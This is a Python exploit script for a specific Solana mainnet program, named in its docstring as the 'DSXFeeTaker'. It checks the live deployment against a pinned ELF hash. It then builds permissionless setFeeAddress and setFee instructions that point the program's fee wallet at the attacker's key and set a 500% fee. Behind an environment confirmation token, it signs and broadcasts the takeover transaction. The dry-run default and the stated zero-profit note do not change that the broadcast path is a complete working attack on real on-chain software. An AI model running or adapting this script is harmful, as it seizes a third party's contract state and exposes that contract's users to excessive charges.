#!/usr/bin/env python3
"""EX-396 DSXFeeTaker guarded builder.

Default: --dry-run, read-only live preflight + prints instructions; never signs.
Broadcast is refused unless:
  CONFIRM_BROADCAST=I_UNDERSTAND_BROADCAST_STATE_TAKEOVER_NO_PROFIT
and SOLANA_PRIVATE_KEY (base58 64-byte secret key) is set in the environment.
The key is read from env only and is never printed or written to disk.
"""
import argparse, base64, hashlib, json, os, struct, sys, urllib.request

PROGRAM = "c7RDNLE2ptRygabJHdP8nsyKFBoYEGksrcqrtccCdsx"
PROGRAMDATA = "GxThCQgaJvnRhrm47wazqy9Svw37UowKKWnM5KN6LWDK"
DATA_PDA = "2cdywn9izhfv5osqdWmggQadMSFN1AeExoeb1UBmURFD"
ADMIN = "EA6dbkbb9VdNYWkEUPga7Vg2hGtoS7VPHQyNisn15yyL"
EXPECTED_ELF_SHA256 = "f8e38dafb834f623726087fec62ffd9f5fe325cc99ea061a753c50fbf9fd802b"
DEFAULT_RPC = "https://api.mainnet-beta.solana.com"
CONFIRM_TOKEN = "I_UNDERSTAND_BROADCAST_STATE_TAKEOVER_NO_PROFIT"

def rpc(url, method, params):
    req = urllib.request.Request(url, data=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=40) as r:
        return json.load(r)

def acct(url, pk):
    r = rpc(url, "getAccountInfo", [pk, {"encoding": "base64", "commitment": "finalized"}])
    if "error" in r: raise RuntimeError(f"getAccountInfo error: {r['error']}")
    return r["result"]["value"]

def decode_state(raw):
    return {"len": len(raw), "fee": struct.unpack("<Q", raw[16:24])[0],
            "feeAddressHex": raw[24:56].hex(), "lastSnapshot": struct.unpack("<Q", raw[56:64])[0],
            "lastSnapshotAddressHex": raw[64:96].hex()}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--broadcast", action="store_true", help="actually sign and send (requires env confirmation)")
    ap.add_argument("--dry-run", action="store_true", help="default read-only mode")
    ap.add_argument("--rpc", default=os.environ.get("SOLANA_RPC_URL", DEFAULT_RPC))
    args = ap.parse_args()
    if args.broadcast and args.dry_run:
        print("ABORT: choose one of --dry-run or --broadcast")
        return 2

    # --- live preflight (always) ---
    slot = rpc(args.rpc, "getSlot", [{"commitment": "finalized"}]).get("result")
    program = acct(args.rpc, PROGRAM)
    programdata = acct(args.rpc, PROGRAMDATA)
    data = acct(args.rpc, DATA_PDA)
    admin = acct(args.rpc, ADMIN)
    if program is None or programdata is None or data is None or admin is None:
        print("ABORT: missing program/programdata/data/admin account")
        return 2
    pd_raw = base64.b64decode(programdata["data"][0])
    elf = pd_raw[45:]
    elf_sha = hashlib.sha256(elf).hexdigest()
    raw = base64.b64decode(data["data"][0])
    state = decode_state(raw)
    preflight = {"slot": slot, "program": PROGRAM, "programdata": PROGRAMDATA, "dataPda": DATA_PDA,
                 "admin": ADMIN, "dataOwner": data["owner"], "programExecutable": program["executable"],
                 "elfSha256": elf_sha, "elfMatchesExpected": elf_sha == EXPECTED_ELF_SHA256,
                 "dataLamports": data["lamports"], "state": state,
                 "oldFeeWallet3TJTExists": acct(args.rpc, "3TJTfpUCHSfTX1yqk7pcCg2UrkLT9KkeuyVEm2u6p5JA") is not None}
    print("PREFLIGHT " + json.dumps(preflight, sort_keys=True))
    if data["owner"] != PROGRAM or not program["executable"] or elf_sha != EXPECTED_ELF_SHA256:
        print("ABORT: program/data deployment does not match pinned ELF or owner")
        return 2

    # --- instruction template ---
    # setFeeAddress discriminator 474eadf740f316ac + 32-byte pubkey; accounts [data writable, admin readonly non-signer]
    # setFee       discriminator 129a1812edd61350 + u64 LE fee;  accounts [data writable, admin readonly non-signer]
    print("NO-BROADCAST REASON: permissionless state takeover only; data PDA holds rent only and charge() requires a victim user signature. Expected net now $0 (see REPORT.md).")

    if not args.broadcast:
        print("DRY-RUN: no key read, no transaction signed or sent.")
        # show what broadcast would do using a placeholder (or derive pubkey only if key present is not needed)
        print(json.dumps({
            "instructions": [
                {"name": "setFeeAddress", "discriminator": "474eadf740f316ac", "accounts": [{"pubkey": DATA_PDA, "isSigner": False, "isWritable": True}, {"pubkey": ADMIN, "isSigner": False, "isWritable": False}], "dataSuffix": "<32-byte attacker fee address>"},
                {"name": "setFee", "discriminator": "129a1812edd61350", "accounts": [{"pubkey": DATA_PDA, "isSigner": False, "isWritable": True}, {"pubkey": ADMIN, "isSigner": False, "isWritable": False}], "dataSuffix": "<u64 LE fee, e.g. 50000 = 500%>"}
            ], "feeLamportsPerTx": 5000, "expectedNetUsdNow": 0}, indent=1))
        return 0

    # --- guarded broadcast path ---
    confirm = os.environ.get("CONFIRM_BROADCAST", "")
    if confirm != CONFIRM_TOKEN:
        print(f"REFUSED: set CONFIRM_BROADCAST={CONFIRM_TOKEN} to broadcast; no transaction sent")
        return 3
    secret = os.environ.get("SOLANA_PRIVATE_KEY", "")
    if not secret:
        print("REFUSED: SOLANA_PRIVATE_KEY is not set; no transaction sent")
        return 3
    try:
        from solders.keypair import Keypair
        from solders.pubkey import Pubkey
        from solders.instruction import Instruction, AccountMeta
        from solders.transaction import Transaction
        from solders.hash import Hash
    except Exception as exc:
        print("REFUSED: solders/solana Python packages are required for the broadcast path: " + str(exc))
        return 3
    try:
        kp = Keypair.from_base58_string(secret)
    except Exception:
        print("REFUSED: SOLANA_PRIVATE_KEY is not a valid base58 64-byte secret key")
        return 3
    payer = kp.pubkey()
    prog = Pubkey.from_string(PROGRAM); data_pk = Pubkey.from_string(DATA_PDA); admin_pk = Pubkey.from_string(ADMIN)
    setaddr = bytes.fromhex("474eadf740f316ac") + bytes(payer)
    setfee = bytes.fromhex("129a1812edd61350") + (50000).to_bytes(8, "little")
    ixs = [
        Instruction(prog, setaddr, [AccountMeta(data_pk, False, True), AccountMeta(admin_pk, False, False)]),
        Instruction(prog, setfee, [AccountMeta(data_pk, False, True), AccountMeta(admin_pk, False, False)]),
    ]
    bh = Hash.from_string(rpc(args.rpc, "getLatestBlockhash", [{"commitment": "finalized"}])["result"]["value"]["blockhash"])
    tx = Transaction.new_signed_with_payer(ixs, payer, [kp], bh)
    # pre-send simulation
    sim_req = rpc(args.rpc, "simulateTransaction", [base64.b64encode(bytes(tx)).decode(),
                 {"encoding": "base64", "sigVerify": False, "replaceRecentBlockhash": True, "commitment": "processed"}])
    sim = (sim_req.get("result") or {}).get("value") or {}
    print("SIMULATION " + json.dumps({"err": sim.get("err"), "logs": (sim.get("logs") or [])[-5:]}))
    if sim.get("err") is not None:
        print("ABORT: simulation failed; not sent")
        return 4
    sent = rpc(args.rpc, "sendTransaction", [base64.b64encode(bytes(tx)).decode(),
                {"encoding": "base64", "skipPreflight": False, "preflightCommitment": "confirmed"}])
    print("BROADCAST_RESULT " + json.dumps(sent))
    return 0

if __name__ == "__main__":
    sys.exit(main())
